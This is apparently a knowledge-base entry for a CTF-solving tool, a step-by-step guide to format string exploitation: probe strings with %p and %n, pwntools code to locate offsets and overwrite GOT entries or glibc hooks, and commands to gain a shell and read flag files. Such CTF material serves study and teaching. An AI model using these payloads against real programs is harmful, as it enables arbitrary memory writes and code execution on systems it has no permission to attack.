---
id: pwn/format-string
title: Format String Exploitation
domain: pwn
tags: [pwn, format-string, printf, %p, %n, got, leak, arbitrary-write, pie, libc]
triggers: [printf, %p, %s, %n, format, leak, got, stack, echo, hello]
summary: Leak stack/PIE/libc via printf format strings and gain arbitrary write with %n to overwrite GOT or hooks.
---
# Format String Exploitation

## 1. Confirm the Bug
Input reflected by `printf(buf)` / `fprintf` / `syslog` without format specifier:
```text
AAAA.%p.%p.%p.%p.%p.%p
AAAA.%x.%x.%x.%x.%x.%x
%1$p.%2$p.%3$p.%4$p
```
- Look for `0x41414141` (or `0x4141414141414141` on x86_64) in output — that is your buffer's stack offset.
- Check for `%s` to dereference a pointer you place on the stack; check `%n` acceptance (`AAAA.%n` may crash if writable — that's expected).

## 2. Find Offsets
```python
from pwn import *
io = process('./chall')
io.sendline(b'AAAA.' + b'.'.join(f'%{i}$p'.encode() for i in range(1, 30)))
out = io.recvline()
# find 0x41414141 position -> buffer offset (e.g., 6)
```
- Map leaked values: identify `main`/PIE address, libc return address, stack address, canary (`...00`).
- Record offset of `buf` (direct parameter) and offsets of saved RIP / libc pointers in `facts.jsonl`.

## 3. Arbitrary Write with %n
`%n` writes count of bytes printed so far to pointer at corresponding argument.
- x86_64: `%hn` writes 2 bytes; place target addresses at the start of buffer, and use positional args to reach them (`%<val>c%<idx>$hn`).
- Build payload with pwntools:
```python
payload = fmtstr_payload(offset, {elf.got['exit']: elf.sym['win']}, write_size='short')
io.sendline(payload)
```
- If PIE: leak PIE base first from stack (`%p`), then compute `got`/`plt` addresses dynamically.
- If libc: leak a libc pointer (`__libc_start_main+243`), compute base, overwrite `__free_hook`/`__malloc_hook` (glibc <2.34) or `exit@got` with `system`/one_gadget.
- If only 4-byte writes needed, use `%hn` twice (low/high 2 bytes), account for byte order and carry.
- `%s` can leak arbitrary memory by writing target address into stack first.

## 4. Restricted Input & Workarounds
- Newline/`\x00` restrictions: avoid addresses containing bad bytes (use `%hhn` partial overwrite of GOT entry; GOT addresses are usually clean except `\x00` in last 2 bytes which is fine if buffer stops there).
- If `printf` output is not echoed, use `%n` to change a control variable or GOT entry blindly; verify via behavior (e.g., call `win`).
- Check whether `%n` is disabled by FORTIFY (`_FORTIFY_SOURCE`) or seccomp; fall back to leak-only (PIE/libc) + another bug.

## 5. Escalate to Shell / Flag
- Overwrite `printf@got`/`exit@got` with `system` or a `win()` function; next call with `/bin/sh` or `cat /flag` argument.
- Or overwrite `__free_hook` with `system` and free a chunk containing `/bin/sh`.
- Verify shell then run `cat /flag; ls -la; find / -name '*flag*' 2>/dev/null`.

## Pitfalls
- `%n` writes count modulo 2^16 for `%hn`; plan two writes and account for the lower-half count already printed.
- If payload is sent with `sendline`, the trailing newline may corrupt addresses at the end; place addresses first and use `send`.
- Re-check offset when switching local vs remote due to environment variables (env changes stack layout). Use leak-based indexing (`%N$p`) instead of fixed offsets where possible.
